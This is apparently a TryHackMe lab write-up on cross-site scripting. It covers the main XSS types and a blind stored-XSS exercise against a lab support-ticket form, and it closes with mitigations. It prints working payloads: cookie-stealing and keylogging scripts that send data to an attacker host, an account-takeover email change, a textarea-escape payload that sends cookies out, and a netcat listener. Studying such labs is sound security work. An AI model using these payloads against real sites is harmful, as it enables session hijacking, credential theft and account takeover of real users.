# Cross-Site Scripting (XSS) — Payload Types & Blind XSS Exploitation

**Category:** Web Application Security — Injection (OWASP Top 10)
**Platform:** TryHackMe
**Target:** Acme IT Support — Support Ticket feature (`10.128.179.203:8080`)

## Overview

This write-up covers the core XSS payload techniques (session stealing, keylogging, business-logic abuse) and the three main XSS types (Reflected, Stored, DOM-based), then applies them practically against a **Blind XSS** scenario in a support-ticketing system — where the payload executes in a staff member's browser rather than the attacker's own, with no direct visual feedback.

## 1. XSS Fundamentals

**Basic detection payload:**
```html
<script>alert('XSS')</script>
```
A popup confirms the application reflects/stores input without sanitizing or encoding it before rendering it as executable JavaScript.

**Session stealing** — exfiltrate the victim's cookies to an attacker-controlled server:
```html
<script>fetch('https://hacker.thm/steal?cookie=' + btoa(document.cookie));</script>
```
`btoa()` base64-encodes the cookie value so it survives safely as part of a URL query string.

**Key logging** — capture everything the victim types (potentially credentials, card numbers, etc.):
```html
<script>
document.onkeypress = function(e) {
    fetch('https://hacker.thm/log?key=' + btoa(e.key));
}
</script>
```

**Business logic abuse** — directly invoke application JavaScript functions the victim's session has access to:
```html
<script>user.changeEmail('attacker@hacker.thm');</script>
```
If this succeeds, the attacker can trigger a password reset to the new (attacker-controlled) email and fully take over the account.

## 2. The Three Core XSS Types

| Type | Persistence | Trigger |
|---|---|---|
| **Reflected XSS** | Non-persistent | Payload is reflected immediately in the response (e.g. search results, error messages) — requires tricking the victim into clicking a crafted link |
| **Stored XSS** | Persistent | Payload is saved server-side (e.g. a comment, a profile field, a support ticket) and executes for every user who later views that content |
| **DOM-based XSS** | Client-side | Vulnerability lives entirely in client-side JavaScript manipulating the DOM unsafely — e.g. `<img src=x onerror="alert('Hacked you again')">` — no server round-trip required for the payload to fire |

## 3. Practical: Blind XSS via Support Tickets

**Setup:** Create a customer account on the Acme IT Support site, log in, and navigate to **Support Tickets**.

**Step 1 — Confirm input reflection.** Create a ticket with "test" as both subject and contents. Viewing the page source shows the submitted text is placed inside a `<textarea>` element.

**Step 2 — Escape the textarea.** Since the input lands inside a `<textarea>`, a raw `<script>` tag alone won't execute — it needs to break out of the textarea context first:
```html
</textarea>test
```
Viewing the ticket's page source confirms the `</textarea>` tag is not being encoded/escaped by the application.

**Step 3 — Confirm JavaScript execution.** Expand the payload to include a working script:
```html
</textarea><script>alert('THM');</script>
```
Viewing the ticket triggers an alert box reading "THM," confirming the ticket-creation feature is vulnerable to stored XSS.

**Step 4 — Exfiltrate the victim's cookies.** Because this is a support ticket, the expected "victim" is a staff member who will view and unknowingly execute the payload when triaging the ticket — this is what makes it **blind** XSS: the attacker has no visual confirmation and must rely on exfiltrated data.

Set up a listener on the attacking machine first:
```bash
nc -nlvp 9001
```
- `-l` — listen mode
- `-p` — port to listen on (9001)
- `-n` — skip DNS resolution of connecting hosts
- `-v` — verbose output

Then submit a ticket with the cookie-stealing payload:
```html
</textarea><script>fetch('http://URL_OR_IP:PORT_NUMBER?cookie=' + btoa(document.cookie));</script>
```

**Payload breakdown:**
- `</textarea>` — closes the textarea field to escape its context
- `<script>...</script>` — opens/closes the injected JavaScript block
- `fetch(...)` — issues the outbound HTTP request carrying the stolen data
- `URL_OR_IP` / `PORT_NUMBER` — the attacker's listener (AttackBox IP/VPN IP and the Netcat port)
- `?cookie=` — query parameter carrying the exfiltrated value
- `btoa(document.cookie)` — base64-encodes the victim's session cookie for safe transport in the URL

When a staff member opens the ticket, their browser executes the script in the context of their own authenticated session, sending their session cookie to the attacker's listener — enabling session hijacking without ever phishing the victim directly or needing them to click an external link.

## Key Takeaways

- **Context matters more than the payload itself.** The same `<script>` tag fails inside a `<textarea>` until the surrounding HTML context is broken out of first — always check *where* in the DOM/HTML structure the input lands before assuming a payload will or won't fire.
- **Blind XSS is especially dangerous in internal/staff-facing tooling** (support tickets, admin dashboards, abuse reports) — the attacker never sees the execution, so detection relies entirely on exfiltration channels and server-side logging.
- **Stored XSS has the highest impact of the three types** because it doesn't require social engineering a victim into clicking a link — any user who later views the stored content is automatically affected.
- Cookie theft via XSS is a direct path to **session hijacking**, bypassing authentication entirely without needing the victim's password.

## Mitigation

- **Output encode/escape all user-supplied data** based on the output context (HTML body, HTML attribute, JavaScript, URL) — contextual encoding, not a single blanket filter.
- Set the **`HttpOnly`** flag on session cookies so they cannot be read via `document.cookie` by injected JavaScript.
- Set the **`Secure`** and **`SameSite`** cookie attributes to reduce exposure over insecure channels and cross-origin requests.
- Implement a strict **Content-Security-Policy (CSP)** header to block inline scripts and restrict allowed script sources.
- Validate and sanitize input server-side regardless of client-side controls, and avoid ever reflecting raw user input back into page markup without encoding.

## Tools Used

- Browser developer tools — inspecting page source / reflected input context
- Netcat — listener for exfiltrated cookie data
- Manual payload crafting — textarea escape, script injection, cookie exfiltration via `fetch()`

---
*Write-up by Fathy Nasef — Red Team / Penetration Testing practice notes.*
